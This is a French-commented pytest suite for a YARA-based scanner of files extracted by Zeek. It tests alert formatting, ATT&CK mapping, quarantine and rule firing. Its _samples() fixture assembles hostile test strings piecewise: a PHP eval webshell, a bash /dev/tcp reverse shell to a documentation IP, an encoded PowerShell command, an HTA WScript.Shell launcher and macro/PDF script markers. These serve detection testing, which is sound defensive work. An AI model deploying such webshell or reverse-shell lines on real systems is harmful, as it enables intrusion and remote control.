# SPDX-License-Identifier: AGPL-3.0-or-later
# Copyright (C) 2026 Nicolas Malok
"""Analyse Yara des fichiers extraits (yara-scan/yara_scan.py, yara/rules, zeek/scripts/file-extract.zeek).

La logique pure (Community ID, sens du transfert, format des alertes, alignement des règles
avec le catalogue ATT&CK) se teste sans yara-python ; le reste est sauté s'il est absent
(la CI l'installe dans une étape dédiée). Les échantillons sont construits par morceaux
pour qu'aucun fichier du dépôt ne ressemble lui-même à un fichier malveillant."""
import gzip
import importlib.util
import io
import json
import os
import re
import sys
import zipfile
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parent.parent
RULES = ROOT / "yara" / "rules"
OWN_RULES = RULES / "ocellane" / "ocellane.yar"

EICAR = ("X5O!P%@AP[4\\PZX54(P^)7CC)7}$" + "EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*").encode()


def _need_yara():
    """yara-python, et non le répertoire yara/ du dépôt (vu comme un paquet sans contenu)."""
    yara = pytest.importorskip("yara")
    if not hasattr(yara, "compile"):
        pytest.skip("yara-python absent")


def _load(name="yara_scan_under_test"):
    spec = importlib.util.spec_from_file_location(name, ROOT / "yara-scan" / "yara_scan.py")
    mod = importlib.util.module_from_spec(spec)
    sys.modules[name] = mod
    spec.loader.exec_module(mod)
    return mod


@pytest.fixture()
def ys():
    mod = _load()
    yield mod
    sys.modules.pop("yara_scan_under_test", None)


def _attack():
    spec = importlib.util.spec_from_file_location("attack_for_yara", ROOT / "portal" / "ocellane" / "attack.py")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


def _own_rules_meta():
    """{nom: {clé: valeur}} des règles maison, lu dans le texte (sans yara-python)."""
    text = OWN_RULES.read_text(encoding="utf-8")
    out = {}
    for m in re.finditer(r"rule\s+(\w+)\s*\{\s*meta:(.*?)\n\s*(strings|condition):", text, re.S):
        meta = dict(re.findall(r'^\s*(\w+)\s*=\s*"?([^"\n]*)"?\s*$', m.group(2), re.M))
        out[m.group(1)] = meta
    return out


# ─── Logique pure ─────────────────────────────────────────────────────────────

# Valeurs calculées par Zeek 6.2 (community-id-logging) sur une capture de test.
@pytest.mark.parametrize("orig,oport,resp,rport,expected", [
    ("192.168.10.20", 40001, "203.0.113.50", 80, "1:DcDnW312BKy/sMFGwrUkNY0ObpI="),
    ("192.168.10.21", 40002, "203.0.113.51", 80, "1:8v/xnm7iIgbvYtlggyoHi7kUhW4="),
    ("192.168.10.22", 40003, "203.0.113.52", 80, "1:V1vTPXQa2rIw4jAhFlxJvNZ9H/w="),
])
def test_community_id_matches_zeek(ys, orig, oport, resp, rport, expected):
    assert ys.community_id(orig, resp, oport, rport, "tcp") == expected
    assert ys.community_id(resp, orig, rport, oport, "tcp") == expected   # indépendant du sens


def test_community_id_rejects_bad_input(ys):
    assert ys.community_id("pas-une-ip", "10.0.0.1", 1, 2) is None
    assert ys.community_id("10.0.0.1", "::1", 1, 2) is None


ZEEK6_RECORD = {
    "ts": "2026-12-15T15:21:34.578303Z", "fuid": "F7E7SCXu1eA5zLCki", "uid": "CRjjxf4K8LTIRCuSx9",
    "id.orig_h": "192.168.10.20", "id.orig_p": 40001, "id.resp_h": "203.0.113.50", "id.resp_p": 80,
    "source": "HTTP", "mime_type": "application/zip", "filename": "update.zip", "is_orig": False,
    "seen_bytes": 184, "total_bytes": 184, "extracted": "HTTP-F7E7SCXu1eA5zLCki", "extracted_cutoff": False,
}


def test_flow_of_follows_transfer_direction(ys):
    # Téléchargement : le serveur (resp) envoie, le poste (orig) reçoit.
    assert ys.flow_of(ZEEK6_RECORD) == ("203.0.113.50", 80, "192.168.10.20", 40001)
    # Envoi (is_orig) : le poste envoie.
    assert ys.flow_of({**ZEEK6_RECORD, "is_orig": True}) == ("192.168.10.20", 40001, "203.0.113.50", 80)
    # Zeek < 6 : tx_hosts / rx_hosts.
    assert ys.flow_of({"tx_hosts": ["198.51.100.7"], "rx_hosts": ["10.0.0.5"]}) == \
        ("198.51.100.7", None, "10.0.0.5", None)


def _match(**kw):
    base = {"rule": "Ocellane_PowerShell_Encoded_Command", "namespace": "ocellane/ocellane", "tags": [],
            "sid": 3000002, "severity": 2, "signature": "YARA Ocellane_PowerShell_Encoded_Command — x",
            "category": "Script suspect", "mitre_technique": "T1059.001", "mitre_tactic": "Execution",
            "reference": None, "strings": [{"id": "$ps", "offset": 0, "count": 1}]}
    return {**base, **kw}


def test_build_alerts_is_eve_alert(ys):
    hashes = {"md5": "m", "sha1": "s1", "sha256": "a" * 64}
    [a] = ys.build_alerts(ZEEK6_RECORD, [("run.ps1", _match())], hashes, 184, True)
    assert a["event_type"] == "alert"
    assert (a["src_ip"], a["dest_ip"]) == ("203.0.113.50", "192.168.10.20")
    assert a["community_id"] == "1:DcDnW312BKy/sMFGwrUkNY0ObpI="
    assert a["alert"]["signature_id"] == 3000002 and a["alert"]["severity"] == 2
    assert a["alert"]["metadata"] == {"mitre_technique_id": ["T1059.001"], "mitre_tactic_name": ["Execution"]}
    assert a["file"]["member"] == "run.ps1" and a["file"]["sha256"] == "a" * 64 and a["file"]["quarantined"]
    assert a["file"]["uid"] == "CRjjxf4K8LTIRCuSx9" and a["app_proto"] == "http"
    json.dumps(a)   # sérialisable tel quel


def test_third_party_rule_gets_stable_derived_sid(ys):
    s1 = ys.rule_sid("Win32_Ransomware_X", "vendor/x/ransomware", {})
    assert s1 == ys.rule_sid("Win32_Ransomware_X", "vendor/x/ransomware", {"sid": "abc"})
    assert ys.DERIVED_SID_BASE <= s1 < ys.DERIVED_SID_BASE + ys.DERIVED_SID_SPAN
    assert ys.rule_sid("r", "ns", {"sid": 3000005}) == 3000005


def test_own_rules_match_attack_catalog():
    """Chaque règle maison a un SID unique dans 3000001-3000999, présent dans
    attack.DETECTIONS avec la même technique et la même tactique."""
    attack = _attack()
    meta = _own_rules_meta()
    assert len(meta) >= 9
    sids = [m["sid"] for m in meta.values()]
    assert len(sids) == len(set(sids))
    catalog = {k: (t, tac) for (s, k, _, t, tac) in attack.DETECTIONS if s == "yara"}
    assert set(catalog) == set(sids), "règles maison et catalogue ATT&CK désalignés"
    for name, m in meta.items():
        assert 3000001 <= int(m["sid"]) <= 3000999, name
        assert m["severity"] in ("1", "2", "3"), name
        tech = m.get("mitre_technique") or None
        assert catalog[m["sid"]][0] == tech, name
        if tech:
            assert tech in attack.TECHNIQUES, name
            assert m["mitre_tactic"] == (catalog[m["sid"]][1] or attack.TECHNIQUES[tech][2]), name
        assert attack.classify({"engine": "yara", "sid": m["sid"]})[1] == tech, name


def test_third_party_yara_alert_is_deduced_as_ingress_transfer():
    attack = _attack()
    a = attack.enrich({"engine": "yara", "sid": "3456789", "signature": "YARA Win32_Trojan_X"})
    assert (a["mitre_tech"], a["mitre_source"]) == ("T1105", "déduit")
    a = attack.enrich({"engine": "yara", "sid": "3456789", "mitre_tech": "T1486"})
    assert a["mitre_source"] == "règle"


def test_compose_wires_extraction_and_scanner():
    yaml = pytest.importorskip("yaml")
    for name in ("docker-compose.yml", "docker-compose.sensors.yml"):
        d = yaml.safe_load((ROOT / name).read_text(encoding="utf-8"))
        svc = d["services"]
        assert "zeek-extract:/zeek/extract" in svc["zeek"]["volumes"], name
        ys_ = svc["yara-scan"]
        assert ys_["network_mode"] == "none" and "profiles" not in ys_, name
        assert {"zeek-logs:/zeek/logs:ro", "zeek-extract:/zeek/extract", "./yara/rules:/rules:ro"} <= set(ys_["volumes"])
        assert "yara-logs:/var/log/ocellane-yara:ro" in svc["filebeat"]["volumes"], name
    for fb in ("filebeat.yml", "filebeat.sensors.yml"):
        assert "/var/log/ocellane-yara/alerts.json" in (ROOT / "filebeat" / fb).read_text(encoding="utf-8")


def test_sources_have_agpl_compatible_licenses():
    allowed = {"MIT", "BSD-2-Clause", "BSD-3-Clause", "ISC", "Apache-2.0", "CC0-1.0", "0BSD",
               "GPL-3.0-only", "GPL-3.0-or-later", "AGPL-3.0-only", "AGPL-3.0-or-later"}
    lines = [ln for ln in (ROOT / "yara" / "sources.conf").read_text(encoding="utf-8").splitlines()
             if ln.strip() and not ln.startswith("#")]
    assert lines
    for ln in lines:
        name, url, _subdir, lic = [x.strip() for x in ln.split("|")]
        assert lic in allowed, name
        assert url.startswith("https://"), name
    script = (ROOT / "scripts" / "update-yara-rules.sh").read_text(encoding="utf-8")
    assert set(re.search(r'ALLOWED_LICENSES="([^"]+)"', script).group(1).split()) == allowed


def test_prune_quarantine_by_age_and_size(ys, tmp_path):
    q = tmp_path / "q"
    q.mkdir()
    old, big, keep = q / "a.bin.gz", q / "b.bin.gz", q / "c.bin.gz"
    for p, size in ((old, 10), (big, 3 << 20), (keep, 10)):
        p.write_bytes(b"x" * size)
        (q / p.name.replace(".bin.gz", ".json")).write_text("{}")
    os.utime(old, (1, 1))
    os.utime(big, (os.path.getmtime(keep) - 10,) * 2)
    assert ys.prune_quarantine(str(q), max_mb=1, days=14) == 2
    assert sorted(p.name for p in q.iterdir()) == ["c.bin.gz", "c.json"]


# ─── Avec yara-python ─────────────────────────────────────────────────────────

def _samples():
    ps = b"powers" + b"hell.exe -nop -w hidden -enc " + b"SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAu" + b"\n"
    php = b"<?php " + b"ev" + b"al(base64_decode($_" + b"POST['c'])); ?>"
    pdf = b"%PDF-1.7\n1 0 obj << /Type /Catalog /Open" + b"Action 2 0 R >>\n2 0 obj << /S /Java" + b"Script /JS (app.alert(1)) >>\n"
    hta = b"<html><hta:" + b"application id=x/><script>var s=new Active" + b"XObject('WScript.Sh" + b"ell');s.Run('calc');</script>"
    miner = b"\x7fELF" + b"\x00" * 60 + b"stratum" + b"+tcp://pool.example:3333 --donate-level 1"
    rev = b"#!/bin/bash\nbash -i >& /dev/" + b"tcp/198.51.100.9/4444 0>&1\n"
    ole = (b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 100 + b"_VBA_PROJECT" + b"\x00" * 10
           + b"Document_Open" + b"\x00" + b"CreateObject(\"WScript.Shell\")")
    mz = b"MZ" + b"\x00" * 200
    return {
        "Ocellane_EICAR_Test_File": (EICAR, {}),
        "Ocellane_PowerShell_Encoded_Command": (ps, {}),
        "Ocellane_Office_Macro_AutoExec": (ole, {}),
        "Ocellane_PDF_Active_Content": (pdf, {}),
        "Ocellane_PHP_Webshell_Generic": (php, {}),
        "Ocellane_HTA_Script_Execution": (hta, {}),
        "Ocellane_Executable_Double_Extension": (mz, {"filename": "Facture_2026.pdf.exe"}),
        "Ocellane_Linux_Coin_Miner": (miner, {}),
        "Ocellane_Reverse_Shell_Script": (rev, {}),
    }


BENIGN = [
    (b"%PDF-1.7\n1 0 obj << /Type /Catalog >>\n", {}),
    (b"<?php echo 'bonjour'; ?>", {}),
    (b"MZ" + b"\x00" * 200, {"filename": "setup.exe"}),
    (b"#!/bin/bash\necho ok\n", {}),
    (b"Get-ChildItem | powershell -Command Write-Host ok", {}),
]


@pytest.fixture()
def rules(ys):
    _need_yara()
    compiled, summary = ys.load_rules(str(RULES))
    assert compiled is not None and not summary["errors"], summary["errors"]
    return compiled


def test_each_own_rule_fires_on_its_sample(ys, rules):
    meta = _own_rules_meta()
    samples = _samples()
    assert set(samples) == set(meta), "chaque règle maison doit avoir son échantillon"
    for name, (data, ext) in samples.items():
        found = {m.rule for m in ys._match(rules, data=data, externals=ext)}
        assert name in found, name


def test_own_rules_stay_quiet_on_benign_files(ys, rules):
    for data, ext in BENIGN:
        assert [m.rule for m in ys._match(rules, data=data, externals=ext)] == [], data[:30]


def test_zip_members_are_scanned_without_duplicate(ys, rules, tmp_path):
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("docs/eicar.com", EICAR)
        z.writestr("readme.txt", b"bonjour")
    p = tmp_path / "a.zip"
    p.write_bytes(buf.getvalue())
    found, errors = ys.scan_file(rules, str(p), {}, "application/zip")
    assert errors == []
    assert [(mb, m["rule"]) for mb, m in found] == [("docs/eicar.com", "Ocellane_EICAR_Test_File")]
    # Archive non compressée : la règle voit aussi l'archive entière ; une seule correspondance gardée.
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_STORED) as z:
        z.writestr("eicar.com", EICAR)
    p.write_bytes(buf.getvalue())
    found, _ = ys.scan_file(rules, str(p), {}, "application/zip")
    assert [(mb, m["rule"]) for mb, m in found] == [("eicar.com", "Ocellane_EICAR_Test_File")]


def _service(ys, tmp_path, monkeypatch):
    logs, extract, state, out = (tmp_path / d for d in ("logs", "extract", "state", "out"))
    for d in (logs, extract, state, out):
        d.mkdir()
    monkeypatch.setattr(ys, "ZEEK_LOG_DIR", str(logs))
    monkeypatch.setattr(ys, "EXTRACT_DIR", str(extract))
    monkeypatch.setattr(ys, "RULES_DIR", str(RULES))
    monkeypatch.setattr(ys, "STATE_DIR", str(state))
    monkeypatch.setattr(ys, "ALERT_LOG", str(out / "alerts.json"))
    return logs, extract, state, out


def test_service_end_to_end(ys, tmp_path, monkeypatch):
    _need_yara()
    logs, extract, state, out = _service(ys, tmp_path, monkeypatch)
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("eicar.com", EICAR)
    (extract / "HTTP-F7E7SCXu1eA5zLCki").write_bytes(buf.getvalue())
    (extract / "HTTP-Fclean").write_bytes(b"PK\x03\x04 pas une vraie archive")
    clean = {**ZEEK6_RECORD, "fuid": "Fclean", "extracted": "HTTP-Fclean", "filename": "ok.zip"}
    no_file = {**ZEEK6_RECORD, "fuid": "Fgone", "extracted": "HTTP-Fgone"}
    not_extracted = {k: v for k, v in ZEEK6_RECORD.items() if k != "extracted"}
    with open(logs / "files.log", "w") as f:
        for rec in (not_extracted, ZEEK6_RECORD, clean, no_file):
            f.write(json.dumps(rec) + "\n")
        f.write('{"incomplet": ')            # ligne en cours d'écriture : relue au passage suivant

    svc = ys.Scanner()
    alerts = svc.run_once()
    assert len(alerts) == 1 and alerts[0]["file"]["member"] == "eicar.com"
    assert list(extract.iterdir()) == []                     # analysés puis effacés
    lines = (out / "alerts.json").read_text().splitlines()
    assert len(lines) == 1 and json.loads(lines[0])["alert"]["signature_id"] == 3000001
    sha = alerts[0]["file"]["sha256"]
    with gzip.open(state / "quarantine" / f"{sha}.bin.gz") as g:
        assert g.read() == buf.getvalue()
    assert oct(os.stat(state / "quarantine" / f"{sha}.bin.gz").st_mode)[-3:] == "600"
    status = json.loads((state / "status.json").read_text())
    assert status["scanned"] == 2 and status["alerts"] == 1 and status["rules"] >= 9

    # Même fichier, même destinataire : pas de seconde alerte dans la période.
    (extract / "HTTP-Fagain").write_bytes(buf.getvalue())
    with open(logs / "files.log", "a") as f:
        f.write("\n" + json.dumps({**ZEEK6_RECORD, "fuid": "Fagain", "extracted": "HTTP-Fagain"}) + "\n")
    assert ys.Scanner.run_once(svc) == []
    assert len((out / "alerts.json").read_text().splitlines()) == 1

    # Reprise après redémarrage : la position de lecture est conservée.
    assert ys.Scanner().new_records() == []


def test_housekeeping_bounds_the_spool(ys, tmp_path, monkeypatch):
    _, extract, _, _ = _service(ys, tmp_path, monkeypatch)
    monkeypatch.setattr(ys, "SPOOL_MAX_MB", 1)
    old = extract / "HTTP-Fold"
    old.write_bytes(b"x")
    os.utime(old, (1, 1))
    for i in range(3):
        p = extract / f"HTTP-F{i}"
        p.write_bytes(b"y" * (600 << 10))
        os.utime(p, (os.path.getmtime(p) + i,) * 2)
    svc = ys.Scanner()
    svc.housekeeping()
    assert sorted(p.name for p in extract.iterdir()) == ["HTTP-F2"]
    assert svc.stats["orphans"] == 1 and svc.stats["dropped"] == 2
